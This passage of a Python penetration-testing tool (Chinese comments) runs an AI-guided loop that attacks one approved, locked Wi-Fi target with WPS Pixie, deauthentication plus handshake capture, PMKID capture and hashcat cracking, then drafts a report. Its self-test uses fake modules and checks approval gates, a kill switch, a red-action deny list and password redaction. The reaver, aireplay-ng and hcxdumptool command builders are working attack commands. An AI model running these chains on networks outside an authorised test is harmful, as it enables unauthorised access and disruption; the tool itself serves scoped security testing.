            if conv.get("rc") not in (None, 0):
                return False, f"转换失败（rc={conv['rc']}）：看证据日志", str(ev)
            if not os.path.exists(hc22000):
                return False, "转换失败：.cap 里无有效握手，未产出 .hc22000", str(ev)
            check = chains.validate_handshake_file(hc22000)
            if check["checked"] and not check.get("has_handshake"):
                return False, "握手校验失败：文件无有效握手", str(ev)
            if self._stop.is_set():
                return False, "已停止：hashcat 前停下", str(ev)
            ok, reason = self._run_hashcat(tid, hc22000, runner, "hashcat")
            return ok, reason, str(ev)
        finally:
            with self._runner_lock:
                self._runner = None
            if self._parallel is not None and tid is not None:
                try:
                    self._parallel.unregister(tid)
                except Exception:
                    pass

    def _attempt_pmkid(self, tid) -> tuple[bool, str, str]:
        """PMKID：hcxdumptool 抓包 -> 转换 -> 校验 -> hashcat。"""
        chains = self._chains()
        target = self._require_locked_target()
        ev = self._evidence_path("pmkid")
        ok, reason = chains.pmkid_tools_present()
        if not ok:
            return False, f"PMKID 工具缺失：{reason}，改走握手链", str(ev)
        runner = self._new_runner(ev)
        with self._runner_lock:
            self._runner = runner
        if self._parallel is not None and tid is not None:
            try:
                self._parallel.register(tid, runner)
            except Exception:
                pass
        try:
            prefix = str(self.evidence_dir / f"WIFI-AUTO-{self._run_id}-pmkid")
            pcapng = prefix + ".pcapng"
            hc22000 = prefix + ".hc22000"
            _remove_stale_file(pcapng)
            _remove_stale_file(hc22000)
            runner.run(chains.pmkid_capture_command(
                str(target["channel"]), prefix, iface="wlan1"),
                timeout_s=TIMEOUT_PMKID_CAPTURE)
            if not os.path.exists(pcapng):
                return False, "PMKID 未抓到包：确认目标在线", str(ev)
            conv = runner.run(
                chains.pmkid_convert_command(pcapng, hc22000),
                timeout_s=TIMEOUT_CONVERT)
            if conv["timed_out"]:
                return False, "PMKID 转换超时被停止", str(ev)
            if conv.get("rc") not in (None, 0):
                return False, f"PMKID 转换失败（rc={conv['rc']}）：看证据日志", str(ev)
            if not os.path.exists(hc22000):
                return False, "PMKID 转换失败：无有效 PMKID", str(ev)
            check = chains.validate_handshake_file(hc22000)
            if check["checked"] and not check.get("has_handshake"):
                return False, "PMKID 校验失败：文件无有效 PMKID/握手", str(ev)
            if self._stop.is_set():
                return False, "已停止：hashcat 前停下", str(ev)
            ok, reason = self._run_hashcat(tid, hc22000, runner,
                                           "PMKID hashcat")
            return ok, reason, str(ev)
        finally:
            with self._runner_lock:
                self._runner = None
            if self._parallel is not None and tid is not None:
                try:
                    self._parallel.unregister(tid)
                except Exception:
                    pass

    def execute(self) -> dict:
        """执行尝试：WPS -> 握手 -> PMKID，失败就换下一个方法，
        破解了就停。一条尝试失败不停整个循环。"""
        self._require_approved()
        target = self._require_locked_target()
        self._set_step("execute", "执行破解中")
        order = self.state.get("attempt_order") or list(ATTEMPT_ORDER)
        if self._chains() is None and not self.dry_run:
            raise WifiAutoLoopError(
                "链模块不在场（平台副本 vizcrack/chains.py 找不到），"
                "执行按失败关闭处理：拒绝。演练模式可先用 dry_run 看流程。")
        ok, reason = (True, "演练：不切信道") if self.dry_run \
            else self._switch_channel()
        if not ok:
            self._record_attempt(order[0], executed=False, success=False,
                                 reason=f"换信道失败：{reason}，不盲跑")
            self.state["status"] = "执行失败：换信道未过"
            self._save_state()
            return {"cracked": False, "attempts": self.state["attempts"],
                    "reason": f"换信道失败：{reason}"}
        cracked = False
        for method in order:
            if self._stop.is_set():
                self._append_log("stopped", step="execute", method=method)
                break
            self._gate_red(method)
            self._check_chain(method)
            if self.dry_run or self._chains() is None:
                chains = self._chains()
                cmd = []
                if chains is not None:
                    if method == "wps":
                        cmd = chains.wps_command(
                            target["bssid"], str(target["channel"]))
                    elif method == "handshake":
                        cmd = chains.handshake_capture_command(
                            str(target["channel"]), "PREFIX")
                    elif method == "pmkid":
                        cmd = chains.pmkid_capture_command(
                            str(target["channel"]), "PREFIX")
                self._record_attempt(method, executed=False, success=False,
                                     reason="演练：未执行，未发包",
                                     evidence="")
                self._append_log("dry_run_attempt", method=method,
                                 command=" ".join(cmd) if cmd else method)
                continue
            tid = self._task_create(method)
            if tid is not None:
                self._task_transition(tid, "攻击中")
            try:
                if method == "wps":
                    success, reason, ev = self._attempt_wps(tid)
                elif method == "handshake":
                    success, reason, ev = self._attempt_handshake(tid)
                else:
                    success, reason, ev = self._attempt_pmkid(tid)
            except Exception as exc:
                success, reason, ev = False, f"任务异常：{exc!r}", ""
            self._record_attempt(method, executed=True, success=success,
                                 reason=reason, evidence=ev, task_id=tid)
            if tid is not None:
                self._task_transition(
                    tid, "已破解" if success else "失败",
                    note=reason if not success else f"{METHOD_NAMES[method]} 已破解")
            if success:
                cracked = True
                break
        self.state["status"] = ("已破解" if cracked else "已完成（未破解）")
        self._save_state()
        return {"cracked": cracked, "attempts": self.state["attempts"]}

    # -- 报告 -------------------------------------------------------------------
    def report(self) -> dict:
        """报告草稿：只取已确认发现；CVSS/CWE 待人工评定——草稿里
        明写这一点，正式报告前须人工评定，绝不编一个向量冒充。"""
        self._require_approved()
        self._set_step("report", "写报告草稿中")
        target = self._require_locked_target()
        findings: list[dict] = []
        for att in self.state.get("attempts", []):
            if not att.get("success"):
                continue
            method = att["method"]
            fix = {
                "wps": "关闭目标 AP 的 WPS，或换不支持 Pixie 攻击的实现；"
                       "已泄露的 PIN 作废。",
                "handshake": "把口令换成不在常用词表里的强口令；"
                            "口令长度与随机性以复核为准。",
                "pmkid": "把口令换成不在常用词表里的强口令；"
                        "检查 PMKID 暴露面。",
            }[method]
            findings.append({
                "finding_id": f"F-AUTO-{len(findings) + 1:03d}",
                "title": f"{METHOD_NAMES[method]} 已破解："
                         f"{target['ssid']}（{target['bssid']}）",
                "severity": "高", "cvss": "待人工评定",
                "cwe": "待人工评定", "assets": [target["ssid"]],
                "status": "已确认",
                "description": f"自主循环以{METHOD_NAMES[method]} "
                               f"在锁定目标上验证出弱点：{att['reason']}。",
                "impact": "同一信道内可冒用该 AP 身份接入内网，"
                          "后续影响以人工复核为准。",
                "reproduce_steps": f"自主循环 {method} 链："
                                   f"证据见 {att['evidence_location'] or '无'}。",
                "fix": fix,
                "evidence_location": att["evidence_location"] or "无",
                "audit_seq": str(self.log_records()[-1]["seq"])
                if self.log_records() else "",
            })
        self.state["findings"] = findings
        self._save_state()
        ai = self._ai()
        res = ai.draft_report_section(findings)
        self.state["excluded"] = res.get("excluded", [])
        self.state["report"] = {"ok": res.get("ok", False),
                                "source": res.get("source", ""),
                                "text": res.get("text", ""),
                                "note": res.get("note", "")}
        self._save_state()
        self._append_log("report", usable=len(findings),
                         excluded=len(res.get("excluded", [])),
                         source=res.get("source", ""),
                         cvss_pending=True)
        return self.state["report"]

    # -- 主驱动 -------------------------------------------------------------------
    def run(self, state: dict | None = None) -> dict:
        """跑完一轮：诊断 -> 选方法 -> 执行 -> 报告。步骤之间查停止标志。"""
        self._require_not_locked()
        self._require_session()
        self._require_locked_target()
        self._require_approved()
        if self.state.get("step") in ("done", "stopped", "refused"):
            raise WifiAutoLoopError(
                "本轮已跑完或已停：换目标要结束会话、用新码重开一场。")
        try:
            if self._stop.is_set():
                raise WifiAutoLoopError("已停止。")
            self.diagnose(state)
            if self._stop.is_set():
                raise WifiAutoLoopError("已停止：诊断后停下。")
            self.select_method()
            if self._stop.is_set():
                raise WifiAutoLoopError("已停止：选方法后停下。")
            result = self.execute()
            if self._stop.is_set():
                raise WifiAutoLoopError("已停止：执行后停下。")
            rep = self.report()
            self._set_step("done", "已完成" if result["cracked"]
                           else "已完成（未破解）")
            self._append_log("run_done", cracked=result["cracked"],
                             report_ok=rep.get("ok", False))
            return {"cracked": result["cracked"],
                    "attempts": self.state["attempts"],
                    "report": rep, "status": self.state["status"]}
        except WifiAutoLoopError as exc:
            if self._stop.is_set():
                self._set_step(self.state.get("step", ""), "已停止")
                self._append_log("run_stopped", reason=str(exc))
                return {"cracked": False, "attempts": self.state["attempts"],
                        "report": None, "status": "已停止",
                        "reason": str(exc)}
            self._set_step(self.state.get("step", ""), "已拒绝")
            self._append_log("run_refused", reason=str(exc))
            raise

    def status(self) -> dict:
        """只读状态（界面轮询用）：步骤、方法、尝试、停止标志。"""
        return {"run_id": self._run_id, "step": self.state.get("step", ""),
                "status": self.state.get("status", ""),
                "serial": self.state.get("serial", ""),
                "target": self.state.get("target"),
                "approved": bool(self.state.get("approved")),
                "method": self.state.get("method", ""),
                "attempts": list(self.state.get("attempts", [])),
                "stop_requested": self._stop.is_set(),
                "log_seq": len(self.log_records())}


def _redact_chain_line(line: str, chains) -> str:
    """链输出红线：reaver 的 PIN/PSK + hashcat 破解行的口令部分。

    reaver 行走 chains.redact_reaver_line；hashcat 破解行
    `WPA*02*<hash>:<password>` 的口令段也打码——证据文件是
    落盘的，PSK 绝不能进。"""
    line = chains.redact_reaver_line(line)
    line = re.sub(r"(WPA\*\d{2}\*[^:]*:).+$", r"\1***", line)
    return line


def cmd_selftest() -> int:
    """自检：假 Kill Switch / 假 WiFi 校验 / 假 AI / 假链模块。

    假链只记命令、不发包、不起真子进程；假 AI 不调 Ollama。
    真机执行不在此列（见文件头“未覆盖”）。"""
    import shutil
    import tempfile

    passed = 0
    failed = 0

    def check(name: str, cond: bool, detail: str = "") -> None:
        nonlocal passed, failed
        print(f"{'PASS' if cond else 'FAIL'}  {name}  {detail}")
        if cond:
            passed += 1
        else:
            failed += 1

    def write_fake_modules(base: Path) -> None:
        """假 p0_kill_switch / wifi_integration / ai_calling（读控制文件）。"""
        (base / "p0_kill_switch.py").write_text(
            "import json, os\n"
            "from pathlib import Path\n"
            "class KillSwitch:\n"
            "    def __init__(self, d=None):\n"
            "        self.dir = Path(d) if d else Path('.')\n"
            "    def _ctl(self):\n"
            "        p = Path(os.environ.get('FAKE_CONTROL', ''))\n"
            "        return json.loads(p.read_text()) if p.exists() else {}\n"
            "    def is_locked(self):\n"
            "        return bool(self._ctl().get('locked'))\n"
            "    def require_not_locked(self):\n"
            "        if self.is_locked():\n"
            "            raise Exception('Kill Switch 已锁定')\n",
            encoding="utf-8")
        (base / "wifi_integration.py").write_text(
            "import json, os\n"
            "from pathlib import Path\n"
            "class WifiIntegration:\n"
            "    def __init__(self, d=None, platform_dir=None, module_dirs=()):\n"
            "        self.dir = Path(d) if d else Path('.')\n"
            "        self._s = None; self._snap = None\n"
            "    def set_session_approved(self, s, a=''):\n"
            "        self._s = s; return {'serial': s}\n"
            "    def lock_target(self, bssid, ssid='', channel=None):\n"
            "        if not self._s:\n"
            "            raise Exception('未登记会话')\n"
            "        if self._snap is not None:\n"
            "            raise Exception('快照已锁定')\n"
            "        self._snap = {'snapshot_hash': 'a' * 64,\n"
            "                      'targets': [{'bssid': bssid, 'ssid': ssid,\n"
            "                                  'channel': channel}],\n"
            "                      'serial': self._s}\n"
            "        return self._snap\n"
            "    def check_chain(self, action, bssid=None):\n"
            "        if not self._s:\n"
            "            return False, '未登记会话'\n"
            "        if self._snap is None:\n"
            "            return False, '目标未锁定'\n"
            "        if bssid != self._snap['targets'][0]['bssid']:\n"
            "            return False, '目标不在锁定快照内'\n"
            "        return True, '批准会话有效，目标在锁定快照内。'\n",
            encoding="utf-8")
        (base / "ai_calling.py").write_text(
            "import json, os\n"
            "from pathlib import Path\n"
            "def _ctl():\n"
            "    p = Path(os.environ.get('FAKE_CONTROL', ''))\n"
            "    return json.loads(p.read_text()) if p.exists() else {}\n"
            "class AICalling:\n"
            "    def __init__(self, d=None, module_dirs=()):\n"
            "        self.dir = Path(d) if d else Path('.')\n"
            "    def set_session_approved(self, s, a=''):\n"
            "        return {'serial': s}\n"
            "    def diagnose(self, state=None):\n"
            "        c = _ctl()\n"
            "        if c.get('diagnose') == 'fallback':\n"
            "            return {'ok': True, 'source': 'fallback',\n"
            "                    'text': '诊断：规则兜底，已发现 1 个 AP。\\n'\n"
            "                    '下一步：锁定目标后选方法。\\nPTES 阶段：威胁建模',\n"
            "                    'note': '模型不可用，这是规则兜底。'}\n"
            "        return {'ok': True, 'source': 'model',\n"
            "                'text': '诊断：已发现 1 个 AP。\\n下一步：锁定目标。'\n"
            "                '\\nPTES 阶段：威胁建模'}\n"
            "    def select_method(self, target):\n"
            "        c = _ctl()\n"
            "        m = c.get('method', 'wps')\n"
            "        if m == 'down':\n"
            "            return {'ok': False, 'source': 'unavailable',\n"
            "                    'kb_hits': [], 'method': None, 'reason': '',\n"
            "                    'text': '', 'note': '模型不可用，方法没选。'}\n"
            "        return {'ok': True, 'source': 'model',\n"
            "                'kb_hits': [{'kb': 'PTES', 'kind': 'doc',\n"
            "                            'ref': 'PTES-2-WIFI-001',\n"
            "                            'title': 'WiFi 侦察', 'snippet': 'WPS'}],\n"
            "                'method': m, 'reason': '模型选了 ' + m,\n"
            "                'text': '模型选了 ' + m}\n"
            "    def draft_report_section(self, findings):\n"
            "        usable = [f for f in findings\n"
            "                  if f.get('status') == '已确认']\n"
            "        if not usable:\n"
            "            return {'ok': False, 'source': 'none', 'text': '',\n"
            "                    'usable': [], 'excluded': [],\n"
            "                    'note': '没有能进报告的已确认发现，草稿没写。'}\n"
            "        return {'ok': True, 'source': 'model',\n"
            "                'text': '## 逐条发现\\n' + usable[0]['title'] + '\\n'\n"
            "                '以上均须人工复核后才能进正式报告。',\n"
            "                'usable': usable, 'excluded': []}\n",
            encoding="utf-8")

    def write_fake_viz(base: Path) -> Path:
        """假平台副本：vizcrack/chains.py + nic.py（只记命令，不发包）。"""
        viz = base / "vizcrack"
        viz.mkdir(parents=True, exist_ok=True)
        (viz / "__init__.py").write_text("", encoding="utf-8")
        (viz / "chains.py").write_text(
            "import json, os, re, time\n"
            "from pathlib import Path\n"
            "WORDLIST = os.path.expanduser('~/sage.policy.txt')\n"
            "MONITOR_IFACE = 'wlan1mon'\n"
            "PMKID_IFACE = 'wlan1'\n"
            "def _ctl():\n"
            "    p = Path(os.environ.get('FAKE_CONTROL', ''))\n"
            "    return json.loads(p.read_text()) if p.exists() else {}\n"
            "def _calls():\n"
            "    p = Path(os.environ.get('FAKE_CALLS', ''))\n"
            "    return p\n"
            "class ChainRunner:\n"
            "    def __init__(self, log_cb=None, progress_cb=None):\n"
            "        self.log_cb = log_cb or (lambda line: None)\n"
            "        self._stopped = False\n"
            "        self.proc = None\n"
            "    def run(self, cmd, timeout_s, parser=None):\n"
            "        c = _ctl()\n"
            "        cp = _calls()\n"
            "        if cp:\n"
            "            with open(cp, 'a', encoding='utf-8') as fh:\n"
            "                fh.write(json.dumps(cmd, ensure_ascii=False) + '\\n')\n"
            "        prog = cmd[0] if cmd else ''\n"
            "        if prog == 'reaver':\n"
            "            if c.get('slow_wps'):\n"
            "                for _ in range(100):\n"
            "                    if self._stopped:\n"
            "                        return {'rc': None, 'timed_out': True,\n"
            "                                'parsed': {}}\n"
            "                    time.sleep(0.05)\n"
            "            mode = c.get('wps', 'fail')\n"
            "            if mode == 'cracked':\n"
            "                self.log_cb(\"WPS PIN: '12345678'\")\n"
            "                self.log_cb(\"WPA PSK: 'hunter2'\")\n"
            "                return {'rc': 0, 'timed_out': False,\n"
            "                        'parsed': {'pin': '12345678',\n"
            "                                   'psk': 'hunter2'}}\n"
            "            if mode == 'locked':\n"
            "                return {'rc': 0, 'timed_out': False,\n"
            "                        'parsed': {'locked_hint': True}}\n"
            "            return {'rc': 0, 'timed_out': False, 'parsed': {}}\n"
            "        if prog == 'airodump-ng':\n"
            "            if '--write' in cmd:\n"
            "                prefix = cmd[cmd.index('--write') + 1]\n"
            "                Path(prefix + '-01.cap').write_text('fake cap',\n"
            "                                                   encoding='utf-8')\n"
            "            return {'rc': 0, 'timed_out': False, 'parsed': {}}\n"
            "        if prog == 'aireplay-ng':\n"
            "            return {'rc': 0, 'timed_out': False, 'parsed': {}}\n"
            "        if prog == 'hcxpcapngtool':\n"
            "            out = cmd[cmd.index('-o') + 1]\n"
            "            Path(out).write_text('WPA*02*aaaa:bbbb\\n',\n"
            "                                 encoding='utf-8')\n"
            "            return {'rc': 0, 'timed_out': False, 'parsed': {}}\n"
            "        if prog == 'hcxdumptool':\n"
            "            if '-o' in cmd:\n"
            "                Path(cmd[cmd.index('-o') + 1]).write_text(\n"
            "                    'fake pcapng', encoding='utf-8')\n"
            "            return {'rc': 0, 'timed_out': False, 'parsed': {}}\n"
            "        if prog == 'hashcat':\n"
            "            if '--show' in cmd:\n"
            "                return {'rc': 0, 'timed_out': False,\n"
            "                        'parsed': {'psk': 'hunter2'}}\n"
            "            mode = c.get('hashcat', 'fail')\n"
            "            if mode == 'cracked':\n"
            "                self.log_cb('WPA*02*aaaa:bbbb:hunter2')\n"
            "                return {'rc': 0, 'timed_out': False,\n"
            "                        'parsed': {'recovered': (1, 1),\n"
            "                                   'psk': 'hunter2'}}\n"
            "            if mode == 'exhausted':\n"
            "                return {'rc': 0, 'timed_out': False,\n"
            "                        'parsed': {'exhausted': True}}\n"
            "            return {'rc': 0, 'timed_out': False, 'parsed': {}}\n"
            "        return {'rc': 0, 'timed_out': False, 'parsed': {}}\n"
            "    def stop(self):\n"
            "        self._stopped = True\n"
            "def wps_command(bssid, channel, iface='wlan1mon'):\n"
            "    return ['reaver', '-i', iface, '-b', bssid, '-c',\n"
            "            str(channel), '-K', '1', '-vv']\n"
            "def handshake_capture_command(channel, prefix, iface='wlan1mon'):\n"
            "    return ['airodump-ng', '--channel', str(channel),\n"
            "            '--ignore-negative-one', '--write', prefix,\n"
            "            '--output-format', 'pcap,csv', iface]\n"
            "def deauth_command(bssid, iface='wlan1mon'):\n"
            "    return ['aireplay-ng', '--deauth', '5', '-a', bssid,\n"
            "            '--ignore-negative-one', iface]\n"
            "def hcxpcapngtool_convert_command(inp, out):\n"
            "    return ['hcxpcapngtool', '-o', out, inp]\n"
            "def hashcat_command(h, wordlist=WORDLIST):\n"
            "    return ['hashcat', '-m', '22000', h, wordlist, '-w', '3']\n"
            "def hashcat_show_command(h):\n"
            "    return ['hashcat', '-m', '22000', h, '--show']\n"
            "def pmkid_capture_command(channel, prefix, iface='wlan1'):\n"
            "    return ['hcxdumptool', '-i', iface, '-c', str(channel),\n"
            "            '--rds=1', '-w', prefix + '.pcapng']\n"
            "def pmkid_convert_command(p, h):\n"
            "    return ['hcxpcapngtool', '-o', h, p]\n"
            "def pmkid_tools_present():\n"
            "    return (False, '缺 hcxdumptool') if _ctl().get('no_pmkid_tools') \\\n"
            "        else (True, 'ok')\n"
            "def validate_handshake_file(path):\n"
            "    try:\n"
            "        txt = Path(path).read_text(encoding='utf-8',\n"
            "                                   errors='replace')\n"
            "    except OSError:\n"
            "        return {'checked': False, 'has_handshake': None,\n"
            "                'tool': 'none', 'reason': '文件不存在'}\n"
            "    if 'WPA*' in txt:\n"
            "        return {'checked': True, 'has_handshake': True,\n"
            "                'tool': 'hc22000', 'reason': '含有效 WPA* 行'}\n"
            "    return {'checked': True, 'has_handshake': False,\n"
            "            'tool': 'hc22000', 'reason': '无有效 WPA* 行'}\n"
            "def parse_reaver_line(line):\n"
            "    return {}\n"
            "def parse_hashcat_line(line):\n"
            "    return {}\n"
            "def redact_reaver_line(line):\n"
            "    line = re.sub(r'(Trying pin\\s*\")[^\"]*(\")', r'\\1********\\2', line)\n"
            "    line = re.sub(r\"(WPS PIN:\\s*')[^']*(')\", r'\\1********\\2', line)\n"
            "    line = re.sub(r\"(WPA PSK:\\s*')[^']*(')\", r'\\1********\\2', line)\n"
            "    return line\n",
            encoding="utf-8")
        (viz / "nic.py").write_text(
            "import json, os\n"
            "from pathlib import Path\n"
            "def _ctl():\n"
            "    p = Path(os.environ.get('FAKE_CONTROL', ''))\n"
            "    return json.loads(p.read_text()) if p.exists() else {}\n"
            "def switch_channel(channel, monitor_iface='wlan1mon',\n"
            "                   attack_iface='wlan1'):\n"
            "    if _ctl().get('switch_channel') is False:\n"
            "        return False, '换信道失败：假验证不过'\n"
            "    return True, '假：信道已切'\n"
            "def wlan1mon_ready(monitor_iface='wlan1mon'):\n"
            "    return True, 'monitor 且 UP'\n",
            encoding="utf-8")
        return base

    _loop_counter = [0]

    def new_loop(td: Path, control: dict, *, dry_run: bool = False) -> WifiAutoLoop:
        """一轮自检用的全新循环：假模块 + 假平台 + 控制文件。"""
        _loop_counter[0] += 1
        data = td / f"platform-data-{_loop_counter[0]}"
        data.mkdir(parents=True, exist_ok=True)
        ctl = td / "fake_control.json"
        ctl.write_text(json.dumps(control, ensure_ascii=False),
                       encoding="utf-8")
        calls = td / "fake_calls.jsonl"
        if calls.exists():
            calls.unlink()
        os.environ["FAKE_CONTROL"] = str(ctl)
        os.environ["FAKE_CALLS"] = str(calls)
        write_fake_modules(td)
        vizdir = write_fake_viz(td)
        return WifiAutoLoop(data, platform_dir=vizdir,
                            module_dirs=(td,), dry_run=dry_run)

    def prep(loop: WifiAutoLoop) -> None:
        loop.register("20261204-0001", "tester")
        loop.lock_target("60:CF:84:66:DE:1D", "asus3000", 6)
        loop.approve("tester")

    with tempfile.TemporaryDirectory() as td:
        td = Path(td)
        # 1. 登记 / 锁定 / 批准的门。
        loop = new_loop(td, {})
        try:
            loop.lock_target("60:CF:84:66:DE:1D", "asus3000", 6)
            check("未登记先锁定被拒", False)
        except WifiAutoLoopError:
            check("未登记先锁定被拒", True)
        try:
            loop.approve("tester")
            check("未锁定先批准被拒", False)
        except WifiAutoLoopError:
            check("未锁定先批准被拒", True)
        try:
            loop.register("bad", "tester")
            check("序号格式不对登记被拒", False)
        except WifiAutoLoopError:
            check("序号格式不对登记被拒", True)
        try:
            loop.run()
            check("未批准先跑被拒", False)
        except WifiAutoLoopError:
            check("未批准先跑被拒", True)
        prep(loop)
        try:
            loop.lock_target("60:CF:84:66:DE:AA", "x", 6)
            check("快照已锁定后改目标被拒", False)
        except WifiAutoLoopError:
            check("快照已锁定后改目标被拒", True)
        check("登记 + 锁定 + 批准走通",
              loop.state["step"] == "approve"
              and loop.state["approved"]["bssid"] == "60:CF:84:66:DE:1D")
        # 2. 红灯动作在立项处就拒。
        for red in ("delete_data", "denial_of_service", "write_prod_db",
                    "persist_backdoor", "out_of_scope"):
            try:
                loop._gate_red(red)
                check(f"红灯拒绝：{red}", False)
            except WifiAutoLoopError:
                check(f"红灯拒绝：{red}", True)
        check("wps-pin 永不在尝试顺序里",
              "wps-pin" not in ATTEMPT_ORDER
              and "wps-pin" not in str(METHOD_START))
        # 3. 快照外目标动作校验被拒。
        loop2 = new_loop(td, {})
        prep(loop2)
        loop2.state["target"] = {"bssid": "60:CF:84:66:DE:99",
                                 "ssid": "other", "channel": 6}
        try:
            loop2._check_chain("wps")
            check("快照外目标动作校验被拒", False)
        except WifiAutoLoopError:
            check("快照外目标动作校验被拒", True)
        # 4. 急停锁定全拒。
        loop3 = new_loop(td, {"locked": True})
        loop3.register("20261204-0001", "tester")
        try:
            loop3.lock_target("60:CF:84:66:DE:1D", "asus3000", 6)
            check("急停锁定时锁定被拒", False)
        except WifiAutoLoopError:
            check("急停锁定时锁定被拒", True)
        # 5. 停止标志：跑之前停，不动任何链。
        loop4 = new_loop(td, {})
        prep(loop4)
        loop4.request_stop("tester")
        out = loop4.run()
        check("跑之前已停止，不跑任何尝试",
              out["status"] == "已停止" and loop4.state["attempts"] == [])
        # 6. 演练模式：只记不执行。
        loop5 = new_loop(td, {}, dry_run=True)
        prep(loop5)
        out = loop5.run()
        calls = (td / "fake_calls.jsonl").read_text(
            encoding="utf-8") if (td / "fake_calls.jsonl").exists() else ""
        check("演练模式不调任何链命令", calls.strip() == "")
        check("演练模式三条尝试都记 executed=False",
              len(out["attempts"]) == 3
              and all(a["executed"] is False for a in out["attempts"]))
        check("演练模式报告说没发现可写",
              out["report"]["ok"] is False)
        # 7. 模型不可用：选方法走固定顺序，不编方法。
        loop6 = new_loop(td, {"method": "down"})
        prep(loop6)
        res = loop6.select_method()
        check("模型不可用时选方法走固定顺序",
              res["order"] == list(ATTEMPT_ORDER))
        check("模型不可用时有兜底记录",
              any(r["event"] == "select_method_fallback"
                  for r in loop6.log_records()))
        # 8. AI 选 handshake：从握手开始，不先打 WPS。
        loop7 = new_loop(td, {"method": "handshake"})
        prep(loop7)
        res = loop7.select_method()
        check("AI 选 handshake 时从握手开始",
              res["order"] == ["handshake", "pmkid"])
        # 9. AI 选 scan / 未知方法：回落到固定顺序。
        loop8 = new_loop(td, {"method": "scan"})
        prep(loop8)
        check("AI 选 scan 时回落固定顺序",
              loop8.select_method()["order"] == list(ATTEMPT_ORDER))
        loop9 = new_loop(td, {"method": "nmap"})
        prep(loop9)
        check("AI 选未知方法时回落固定顺序",
              loop9.select_method()["order"] == list(ATTEMPT_ORDER))
        # 10. 诊断兜底来源标明。
        loop10 = new_loop(td, {"diagnose": "fallback"})
        prep(loop10)
        d = loop10.diagnose()
        check("诊断兜底来源标明 fallback", d["source"] == "fallback")
        # 11. 真链（假的）：WPS 破解就停，找得到证据，PIN/PSK 不进日志。
        loop11 = new_loop(td, {"wps": "cracked"})
        prep(loop11)
        out = loop11.run()
        check("WPS 破解后停下，不再试握手",
              out["cracked"] is True and len(out["attempts"]) == 1
              and out["attempts"][0]["method"] == "wps")
        check("破解后有已确认发现",
              len(loop11.state["findings"]) == 1
              and loop11.state["findings"][0]["status"] == "已确认")
        check("报告草稿写出来了",
              out["report"]["ok"] is True)
        log_text = loop11.log_path.read_text(encoding="utf-8")
        state_text = loop11.state_path.read_text(encoding="utf-8")
        ev_text = "".join(
            p.read_text(encoding="utf-8", errors="replace")
            for p in loop11.evidence_dir.glob("*.log"))
        check("PIN 不进日志/状态/证据",
              "12345678" not in log_text + state_text + ev_text)
        check("PSK 不进日志/状态/证据",
              "hunter2" not in log_text + state_text + ev_text)
        check("证据文件存在", bool(list(loop11.evidence_dir.glob("*.log"))))
        check("日志链完整", loop11.verify_log() is None)
        check("CVSS/CWE 标明待人工评定",
              loop11.state["findings"][0]["cvss"] == "待人工评定")
        # 12. WPS 失败 -> 握手 -> PMKID，失败不中断循环。
        loop12 = new_loop(td, {"wps": "fail", "hashcat": "fail",
                               "no_pmkid_tools": False})
        prep(loop12)
        out = loop12.run()
        check("三条方法都试过才停",
              [a["method"] for a in out["attempts"]]
              == ["wps", "handshake", "pmkid"]
              and out["cracked"] is False)
        check("全失败时报告说没发现可写",
              out["report"]["ok"] is False)
        # 13. 换信道失败：不盲跑，不调链。
        loop13 = new_loop(td, {"switch_channel": False})
        prep(loop13)
        out = loop13.run()
        calls = (td / "fake_calls.jsonl").read_text(
            encoding="utf-8") if (td / "fake_calls.jsonl").exists() else ""
        check("换信道失败就不调链",
              "reaver" not in calls and "airodump-ng" not in calls)
        check("换信道失败记在尝试里",
              any("换信道失败" in a["reason"]
                  for a in out["attempts"]))
        # 14. 跑中途停止：杀当前链，停在步骤之间。
        import threading as _th
        loop14 = new_loop(td, {"wps": "fail", "slow_wps": True})
        prep(loop14)
        result: dict = {}

        def _run():
            try:
                result["out"] = loop14.run()
            except WifiAutoLoopError as exc:
                result["err"] = str(exc)

        t = _th.Thread(target=_run, daemon=True)
        t.start()
        time.sleep(0.3)
        loop14.request_stop("tester")
        t.join(timeout=10)
        check("跑中途停止能停下",
              result.get("out", {}).get("status") == "已停止"
              or "err" in result)
        check("停止后不再试下一条",
              len(loop14.state["attempts"]) <= 1)
        # 15. 第二轮不 reset 拒绝；reset 后能重新登记。
        try:
            loop11.run()
            check("同一轮跑第二次被拒", False)
        except WifiAutoLoopError:
            check("同一轮跑第二次被拒", True)
        loop11.reset()
        loop11.register("20261204-0002", "tester")
        check("reset 后能重新登记",
              loop11.state["serial"] == "20261204-0002")
        check("全程日志链完整", loop11.verify_log() is None)
        # 16. hashcat 前腾显存：本机无 ollama/nvidia-smi 时不报错、
        # 不拒绝（best-effort，跳过检查）；显存不足时明确拒绝。
        loop16 = new_loop(td, {})
        prep(loop16)
        ok, note = loop16._free_gpu_for_hashcat()
        check("无模型服务/nvidia-smi 时腾显存不报错",
              isinstance(ok, bool) and isinstance(note, str))
        check("腾显存记进日志",
              any(r["event"] == "gpu_free"
                  for r in loop16.log_records()))
        _orig_run = subprocess.run

        def _fake_low(cmd, **kw):
            class _R:
                returncode = 0
                stdout = "417\n"
            return _R()

        subprocess.run = _fake_low
        try:
            ok, note = loop16._free_gpu_for_hashcat()
        finally:
            subprocess.run = _orig_run
        check("空闲显存不足时 hashcat 前拒绝",
              ok is False and "417" in note)
        check("显存不足也记进日志",
              any(r["event"] == "gpu_free"
                  and r.get("free_mib") == 417
                  for r in loop16.log_records()))
        # 17. PMKID 命令用 7.x 写法：--rds 不用 --enable_status，
        # -w 不用 -o（2026-12-01 真机：老写法直接被 7.1.2 拒了）。
        cmd = loop16._chains().pmkid_capture_command("6", "PREFIX")
        check("PMKID 命令用 --rds=1，不用 --enable_status",
              "--rds=1" in cmd
              and "--enable_status=1" not in cmd)
        check("PMKID 命令用 -w 写文件，不用 -o",
              "-w" in cmd and "-o" not in cmd)

    print(f"自检：{passed}/{passed + failed} 通过。")
    print("未覆盖：真实 Kali 上对 asus3000 的真链执行（自检用假链，"
          "只记命令、不发包）；真 Ollama 模型调用（自检用假 AI）；"
          "多目标、7x24 无人值守、MCP。")
    return 0 if failed == 0 else 1


def main(argv: list[str] | None = None) -> int:
    args = list(sys.argv[1:] if argv is None else argv)
    if args == ["selftest"]:
        return cmd_selftest()
    print("用法：python3 wifi_auto_loop.py selftest")
    return 2


if __name__ == "__main__":
    raise SystemExit(main())
